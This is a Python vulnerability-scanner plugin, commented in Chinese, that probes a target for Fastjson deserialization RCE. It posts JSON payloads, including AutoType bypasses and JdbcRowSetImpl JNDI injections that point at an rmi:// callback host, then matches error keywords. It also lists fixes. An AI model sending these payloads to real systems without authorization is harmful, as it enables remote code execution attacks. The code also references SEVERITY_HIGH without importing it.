"""Fastjson 反序列化 RCE 检测 POC"""

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL


class FastjsonRCEPOC(BasePOC):
    tags = ["fastjson", "java", "rce"]
    name = "Fastjson 反序列化 RCE 漏洞"
    severity = SEVERITY_CRITICAL
    category = "反序列化漏洞"

    # Fastjson 反序列化探测 payload
    # 通过报错/延迟/DNSLog 判断
    PAYLOADS = [
        # 1.7.36 之前版本 - 基于报错
        (
            '{"name":{"@type":"java.lang.AutoCloseable"}}',
            None,  # 无 DNSLog，基于报错
            "Fastjson <1.2.36 报错检测"
        ),
        # 基于 dnslog 的检测（需要 DNSLog 平台）
        # 1.2.36 ~ 1.2.47 通用
        (
            '{"name":{"@type":"java.net.Inet4Address","val":"{{dns}}"}}',
            "dns",
            "Fastjson 1.2.36-1.2.47 DNSLog检测"
        ),
        # 1.2.68 及以下 checkAutoType
        (
            '{"name":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}}',
            None,
            "Fastjson AutoType bypass"
        ),
        # error 注入（有回显）
        (
            '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://{{dns}}/exploit","autoCommit":true}',
            "dns",
            "Fastjson JdbcRowSetImpl JNDI注入"
        ),
        # 1.2.83 绕过
        (
            '{"name":{"@type":"java.util.HashMap","@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://{{dns}}/a","autoCommit":true}}',
            "dns",
            "Fastjson 1.2.83 bypass"
        ),
    ]

    DNSLOG_DOMAIN = "dnslog.cn"  # 替换为实际域名

    async def check(self):
        """
        Fastjson 反序列化 RCE 检测

        检测方式：
        1. 报错回显（无 DNSLog 时可用）
        2. DNSLog 回调（需外网可访问的 DNSLog 平台）

        修复方案：
        1. 升级 Fastjson 到最新版（>=1.2.83）
        2. 开启 safeMode（完全禁止 AutoType）
        3. 使用 Jackson 等替代库
        """
        import random, string

        target = self.target.url.rstrip("/")
        dns_domain = self.DNSLOG_DOMAIN

        for payload_template, uses_dnslog, desc in self.PAYLOADS:
            if uses_dnslog and (not dns_domain or dns_domain == "dnslog.cn"):
                continue  # 跳过需要 DNSLog 的 payload

            if uses_dnslog:
                rand = "".join(random.choices(string.ascii_lowercase, k=8))
                payload = payload_template.replace("{{dns}}", f"{rand}.{dns_domain}")
            else:
                payload = payload_template

            # 测试 JSON 参数
            test_url = target
            resp = await self.http.post(
                test_url,
                data=payload,
                headers={"Content-Type": "application/json"}
            )
            if not resp:
                continue

            text = resp.get("text", "")
            status = resp.get("status", 0)

            # 报错特征
            error_keywords = [
                "fastjson", "JSONException", "autoType",
                "setDataSourceName", "JdbcRowSetImpl",
                "com.alibaba.fastjson",
            ]
            for kw in error_keywords:
                if kw.lower() in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=target,
                        detail=f"目标可能存在 {desc}",
                        evidence=f"Payload: {payload[:200]}\n"
                               f"响应包含特征: {kw}\n"
                               f"响应状态: {status}",
                        solution="1. 升级 Fastjson 到最新版（>=1.2.83）\n"
                                "2. 开启 safeMode：ParserConfig.getGlobalInstance().setSafeMode(true)\n"
                                "3. 使用 Jackson 等替代库\n"
                                "4. 如无法升级，配置 AutoType 白名单"
                    ))
                    return True

            # 500 错误也可能是 fastjson 解析异常
            if status == 500 and len(text) > 0:
                if "json" in text.lower() or "exception" in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=SEVERITY_HIGH,  # 降一级，需确认
                        target=target,
                        detail=f"目标返回 500 错误，可能存在 {desc}（需人工验证）",
                        evidence=f"Payload: {payload[:200]}\n响应状态: 500",
                        solution="请人工验证该问题，确认后参考上述修复方案"
                    ))
                    return True

        # DNSLog 检测需要用户手动查询平台，这里只做提示
        if any(p[1] == "dns" for p in self.PAYLOADS):
            self.logger.log(
                f"[Fastjson] 如需完整检测，请配置 DNSLOG_DOMAIN 为实际域名，"
                f"并手动查询 DNSLog 平台是否有来自目标的查询记录。"
            )

        return None